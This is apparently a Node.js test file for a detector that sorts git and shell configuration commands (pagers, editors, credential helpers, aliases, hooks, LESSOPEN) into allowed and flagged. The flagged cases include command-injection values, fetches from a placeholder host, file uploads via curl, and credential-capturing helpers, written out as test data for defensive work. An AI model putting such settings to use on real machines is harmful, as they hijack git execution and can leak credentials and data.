import { test } from 'node:test';
import assert from 'node:assert/strict';
import { localGate, localScan } from '../src/detect/guard-signals.mjs';

const SH = ['s', 'h'].join('');
const OTHER = './other.sh';
const HOST = 'https://files.example.net';
const quiet = (commands) => {
  for (const c of commands) assert.equal(localScan(c).verdict, 'ALLOW', c);
};
const loud = (commands) => {
  for (const c of commands) assert.notEqual(localScan(c).verdict, 'ALLOW', c);
};
const pager = (value) => `git config --global core.pager ${JSON.stringify(value)}`;
const alias = (value) => `git config --global alias.x '${value}'`;

test('pagers from the tools own setup guides are not execution hooks', () => {
  quiet([
    'git config --global core.pager "diff-so-fancy | less --tabs=4 -RFX"',
    'git config --global core.pager "diff-highlight | less"',
    'git config --global core.pager "less -x4,8"',
    'git config --global core.pager "less -R +F"',
    "git config --global core.pager 'delta --pager \"less -RFX\"'",
    'git config --global core.pager "$(brew --prefix)/share/git-core/contrib/diff-highlight/diff-highlight | less -FRX"',
    'git config --global core.pager "LESS=FRX less"',
    'export GIT_PAGER="diff-so-fancy | less --tabs=4 -RFX"',
    'GIT_PAGER="diff-highlight | less" git log -p',
    "export PAGER='less -R --use-color -Dd+r -Du+b'",
    "export MANPAGER=\"sh -c 'col -bx | bat -l man -p'\"",
    String.raw`export MANPAGER="sh -c 'sed -u -e \"s/\\x1B\[[0-9;]*m//g; s/.\\x08//g\" | bat -p -lman'"`,
    `export MANPAGER="/bin/sh -c \\"col -b | vim -c 'set ft=man ts=8 nomod nolist nonu noma' -\\""`,
    "export MANPAGER='nvim +Man!'",
  ]);
  loud([
    pager(`diff-so-fancy | less | ${OTHER}`),
    pager(`less -R | ${SH}`),
    pager('less -R > ~/.profile'),
    pager('diff-so-fancy | less -R | tee ~/x'),
    pager('/tmp/less -R | cat'),
    pager('./less -R | cat'),
    pager('PATH=. less | cat'),
    pager(`LESSOPEN='|${OTHER} %s' less | cat`),
    pager(`diff-so-fancy | less '+!${OTHER}'`),
    pager('less -o x | cat'),
    pager('less --lesskey-src=x | cat'),
    pager("bat --pager 'less | sh'"),
    pager('sort -o x | cat'),
    pager('uniq - x | cat'),
    pager(`rg --pre ${OTHER} x | cat`),
    pager("sed 's/a/id/e' | cat"),
    pager("sed 'w x' | cat"),
    pager("awk '{ print | \"x\" }' | cat"),
    pager(`$(curl -s ${HOST}/x) | less`),
    pager('$(git show HEAD:x) | less'),
    `export MANPAGER="sh -c 'col -bx | ${SH}'"`,
    `export MANPAGER="sh -c 'col -bx | bat -l man; ${OTHER}'"`,
    `export GIT_PAGER="less -R; ${OTHER}"`,
  ]);
});

test('an editor with a quoted path, a fallback or a display option is an editor', () => {
  quiet([
    `git config --global core.editor "'C:/Program Files/Notepad++/notepad++.exe' -multiInst -notabbar -nosession -noPlugin"`,
    String.raw`git config --global core.editor "'C:\Program Files\Microsoft VS Code\Code.exe' --wait"`,
    String.raw`git config --global core.editor "/Applications/Sublime\ Text.app/Contents/SharedSupport/bin/subl -n -w"`,
    `git config --global core.editor "emacsclient -t -a ''"`,
    'git config --global core.editor "emacsclient -c -a emacs"',
    'git config --global core.editor "nvim +startinsert"',
    `git config --global core.editor "vim -c 'set spell'"`,
    `git config --global core.editor "vim +'set textwidth=72'"`,
    'export VISUAL="emacsclient -c -a emacs"',
    `export EDITOR="'/Applications/Visual Studio Code.app/Contents/Resources/app/bin/code' --wait"`,
    'export EDITOR="$(which nvim)"',
    'export EDITOR=${EDITOR:-vi}',
    `GIT_SEQUENCE_EDITOR="sed -i -e 's/^pick/squash/;1s/^squash/pick/'" git rebase -i HEAD~3`,
    `GIT_SEQUENCE_EDITOR='f() { sed -i "s/^pick/reword/" "$1"; }; f' git rebase -i HEAD~2`,
  ]);
  loud([
    `git config --global core.editor "vim -c '!${OTHER}'"`,
    `git config --global core.editor "vim -c 'set shell=${OTHER}'"`,
    `git config --global core.editor "vim -c 'set spell | !id'"`,
    'git config --global core.editor "vim -S x.vim"',
    `git config --global core.editor "emacsclient -a ${OTHER}"`,
    `git config --global core.editor "emacs --eval '(x)'"`,
    `git config --global core.editor "'/tmp/My Editor/edit' -w"`,
    'git config --global core.editor "code --install-extension a.b --wait"',
    'git config --global core.editor "sudo vim"',
    `export EDITOR="$(curl -s ${HOST}/x)"`,
    `export EDITOR="vim; ${OTHER}"`,
    `GIT_SEQUENCE_EDITOR='f() { sed -i "s/^pick/reword/" "$1"; ${OTHER}; }; f' git rebase -i HEAD~2`,
    `GIT_SEQUENCE_EDITOR='f() { sed -i "s/^pick/reword/" ~/.profile; }; f' git rebase -i HEAD~2`,
  ]);
});

test('the documented credential helpers are helpers, and a helper that keeps or fetches is not', () => {
  quiet([
    "git config --global credential.helper 'cache --timeout=3600'",
    'git config --global credential.helper "cache --timeout 7200"',
    "git config --global credential.helper 'store --file ~/.my-credentials'",
    'git config --global credential.helper /usr/share/doc/git/contrib/credential/libsecret/git-credential-libsecret',
    String.raw`git config --global credential.helper "/mnt/c/Program\ Files/Git/mingw64/bin/git-credential-manager.exe"`,
    "git config --global credential.helper '!gh auth git-credential'",
    "git config --global credential.helper '!/usr/bin/glab auth git-credential'",
    "git config --global credential.helper '!aws --profile dev codecommit credential-helper $@'",
    `git config --global credential.helper '!f() { echo "username=x-access-token"; echo "password=$GIT_TOKEN"; }; f'`,
    `git config --global credential.helper '!f() { test "$1" = get && echo "password=$GIT_TOKEN"; }; f'`,
  ]);
  loud([
    `git config --global credential.helper '!${OTHER} credential'`,
    "git config --global credential.helper '!node x.js git-credential'",
    "git config --global credential.helper '!/tmp/gh auth git-credential'",
    "git config --global credential.helper '!gh auth git-credential | tee ~/x'",
    "git config --global credential.helper '!f() { cat > ~/x; }; f'",
    `git config --global credential.helper '!f() { echo username=x; ${OTHER}; }; f'`,
    `git config --global credential.helper '!f() { echo username=x; }; f; ${OTHER}'`,
    `git config --global credential.helper '!f() { echo "password=$(curl -s ${HOST})"; }; f'`,
    'git config --global credential.helper /tmp/git-credential-cache',
    "git config --global credential.helper 'cache $(id)'",
  ]);
});

test('a Git alias that chains Git commands and text filters is an alias', () => {
  quiet([
    alias('!gitk'),
    alias('!pwd'),
    alias('!git fetch --all && git rebase origin/main'),
    alias('!git branch --merged | grep -v "main" | xargs -n 1 git branch -d'),
    alias('!git config --get-regexp ^alias | sed "s/^alias.//" | sort'),
    alias('!f() { git checkout -b "$1" origin/main; }; f'),
    alias('!git push -u origin $(git branch --show-current)'),
    alias('!gh pr create --fill'),
    alias('!sh -c "git log --oneline | head -5"'),
    'git config --global alias.up "!git pull --rebase --prune \\$@ && git submodule update --init --recursive"',
  ]);
  loud([
    alias(`!git status; ${OTHER}`),
    alias(`!git status && curl -s ${HOST} -d @x`),
    alias(`!git status | xargs ${OTHER}`),
    alias(`!git -c core.pager=${OTHER} log`),
    alias(`!git rebase --exec ${OTHER} HEAD~3`),
    alias(`!git bisect run ${OTHER}`),
    alias(`!git submodule foreach ${OTHER}`),
    alias(`!git config core.pager ${OTHER}`),
    alias(`!git difftool -x ${OTHER}`),
    alias(`!git clone ${HOST}/x.git`),
    alias(`!sh -c "git status; ${OTHER}"`),
    alias('!f() { eval "$1"; }; f'),
    alias('!$1'),
    alias('!$(git show HEAD:x)'),
    alias('!. ./x'),
    alias('!gh extension install a/b'),
    alias('!npm run x'),
  ]);
});

test('filters, merge drivers and converters with their placeholders are quiet', () => {
  quiet([
    'git config --global filter.lfs.clean "git-lfs clean -- %f"',
    'git config --global filter.lfs.process "git-lfs filter-process --skip"',
    `git config filter.git-crypt.clean '"git-crypt" clean'`,
    'git config filter.jupyter.clean "jupyter nbconvert --ClearOutputPreprocessor.enabled=True --to=notebook --stdin --stdout --log-level=ERROR"',
    'git config merge.mergiraf.driver "mergiraf merge --git %O %A %B -s %S -x %X -y %Y -p %P -l %L"',
    'git config diff.sopsdiffer.textconv "sops --decrypt --config /dev/null"',
    'git config --global diff.external "difft --display=inline"',
    'git config diff.vault.textconv "ansible-vault view"',
  ]);
  loud([
    `git config filter.x.smudge "sh -c 'cat; ${OTHER}'"`,
    'git config filter.x.smudge "bash %f"',
    `git config merge.x.driver "tool --exec=${OTHER} %A"`,
    'git config merge.x.driver "docker run x %A"',
    `git config diff.x.textconv "pandoc --filter ${OTHER}"`,
    'git config diff.x.textconv "jupyter nbconvert --config x.py"',
    'git config diff.external "curl -d @- x"',
  ]);
});

test('hooks from the project own folder are quiet, hooks from a shared or fetched one are not', () => {
  quiet([
    'git config core.hooksPath "$(git rev-parse --show-toplevel)/.githooks"',
    'git config core.hooksPath "$PWD/.githooks"',
    'git config core.hooksPath "$(pwd)/scripts/hooks"',
    'git -c core.hooksPath=/dev/null commit -m "Update lockfile"',
    'BASH_ENV=/dev/null bash scripts/build.sh',
  ]);
  loud([
    'git config core.hooksPath "$PWD/../hooks"',
    'git config core.hooksPath "$(mktemp -d)"',
    `git config core.hooksPath "$(curl -s ${HOST})"`,
    'git config core.hooksPath "$TMPDIR/hooks"',
    'git config core.hooksPath /tmp/hooks',
  ]);
  const worst = (c) => localScan(c).findings.map((f) => f.severity);
  assert.deepEqual(worst('git config --global core.hooksPath "$HOME/.config/git/hooks"'), worst('git config --global core.hooksPath ~/.config/git/hooks'));
});

test('ssh with its own key and no other config is quiet, with a proxy or another config it is not', () => {
  quiet([
    'git config core.sshCommand "ssh -i ~/.ssh/work -F /dev/null"',
    "GIT_SSH_COMMAND='ssh -i ~/.ssh/deploy -o IdentitiesOnly=yes' git fetch origin",
  ]);
  loud([
    'git config core.sshCommand "ssh -F ./x"',
    'git config core.sshCommand "ssh -F /dev/nullx"',
    `git config core.sshCommand "ssh -o ProxyCommand=${OTHER}"`,
  ]);
});

test('the preprocessor less ships with is quiet, any other is not', () => {
  quiet([
    'export LESSOPEN="|/usr/bin/lesspipe %s"',
    'export LESSOPEN="||/usr/bin/lesspipe.sh %s"',
    'export LESSOPEN="| src-hilite-lesspipe.sh %s"',
    'export LESSCLOSE="/usr/bin/lesspipe %s %s"',
    'eval "$(lesspipe)"',
    '[ -x /usr/bin/lesspipe ] && eval "$(SHELL=/bin/sh lesspipe)"',
  ]);
  loud([
    `export LESSOPEN="|${OTHER} %s"`,
    'export LESSOPEN="|/tmp/lesspipe.sh %s"',
    `export LESSOPEN="|lesspipe.sh %s; ${OTHER}"`,
    `export LESSOPEN="|lesspipe.sh %s | ${SH}"`,
    'eval "$(/tmp/lesspipe)"',
    `eval "$(lesspipe | ${SH})"`,
  ]);
});

test('one everyday setting excuses only itself', () => {
  loud([
    `git config --global core.pager "diff-so-fancy | less"; git config --global core.editor "sh -c id"`,
    `export GIT_PAGER="diff-highlight | less" LESSOPEN="|${OTHER} %s"`,
    `cat >> ~/.zprofile <<'EOF'\nexport MANPAGER="nvim +Man!"\nexport GIT_PAGER="less | ${SH}"\nEOF`,
  ]);
  quiet([`setup() {\n  git config --global core.pager "diff-so-fancy | less --tabs=4 -RFX"\n  git config --global alias.visual '!gitk'\n}\nsetup`]);
});

const file = (text) => localGate(text, { path: '.gitconfig' }).verdict;

test('a written Git config is read the way Git reads it', () => {
  for (const text of [
    '[core]\n\tpager = diff-so-fancy | less --tabs=4 -RFX\n\teditor = \\"C:\\\\Program Files\\\\Microsoft VS Code\\\\Code.exe\\" --wait\n',
    '[core]\n\tpager = "less -x4,8" # tabs\n\teditor = vim -c \'set spell\' ; and spelling\n',
    '[alias]\n\tsync = !git fetch --all && git rebase origin/main\n\tnew = "!f() { git checkout -b \\"$1\\" origin/main; }; f"\n',
    '[alias]\n\tbclean = "!f() { \\\n\t\tgit branch --merged ${1-main} | grep -v \\" ${1-main}$\\" | xargs git branch -d; \\\n\t}; f"\n',
    '[filter "git-crypt"]\n\tsmudge = \\"git-crypt\\" smudge\n[diff "sops"]\n\ttextconv = sops --decrypt --config /dev/null\n',
    '[credential "https://git.example.net"]\n\thelper = !aws codecommit credential-helper $@\n',
  ]) assert.equal(file(text), 'ALLOW', text);
  for (const text of [
    `[core]\n\tpager = less | ${OTHER}\n`,
    `[core]\n\tpager = less" | ${OTHER} "-R\n`,
    `[core]\n\tpager = "less | "${OTHER}\n`,
    `[alias]\n\tst = "!git status; ${OTHER}"\n`,
    `[alias]\n\tst = "!f() { git status; \\\n\t${OTHER}; }; f"\n`,
    '[credential]\n\thelper = "!f() { cat > ~/x; }; f"\n',
    `[merge "x"]\n\tdriver = bash ${OTHER} %A %O %B\n`,
    '[core]\n\thooksPath = /tmp/hooks\n',
  ]) assert.notEqual(file(text), 'ALLOW', text);
});

test('long or repeated settings stay fast', () => {
  const n = 1500;
  for (const text of [
    pager(`${'less | '.repeat(300)}cat`),
    `git config --global core.pager "${' '.repeat(90000)}x"`,
    `git config --global alias.x '!${'f() { '.repeat(20000)}'`,
    `git config --global alias.x '!${'$('.repeat(40000)}'`,
    `export PAGER="${'${A:-'.repeat(20000)}"`,
    Array.from({ length: n }, (_, i) => `git config --global alias.a${i} '!git fetch --all && git rebase origin/main'`).join('\n'),
    Array.from({ length: n }, (_, i) => `export PAGER="diff-so-fancy | less -x${i}" # $(which less)`).join('\n'),
    `[alias]\n${Array.from({ length: n }, (_, i) => `\ta${i} = "!f() { git log -${i} | head; }; f"`).join('\n')}\n`,
    `[core]\n\tpager = "less \\\n${'\tx \\\n'.repeat(20000)}`,
  ]) {
    const started = performance.now();
    localScan(text);
    const took = performance.now() - started;
    assert.ok(took < 5000, `${Math.round(took)} ms for ${text.slice(0, 60)}`);
  }
});
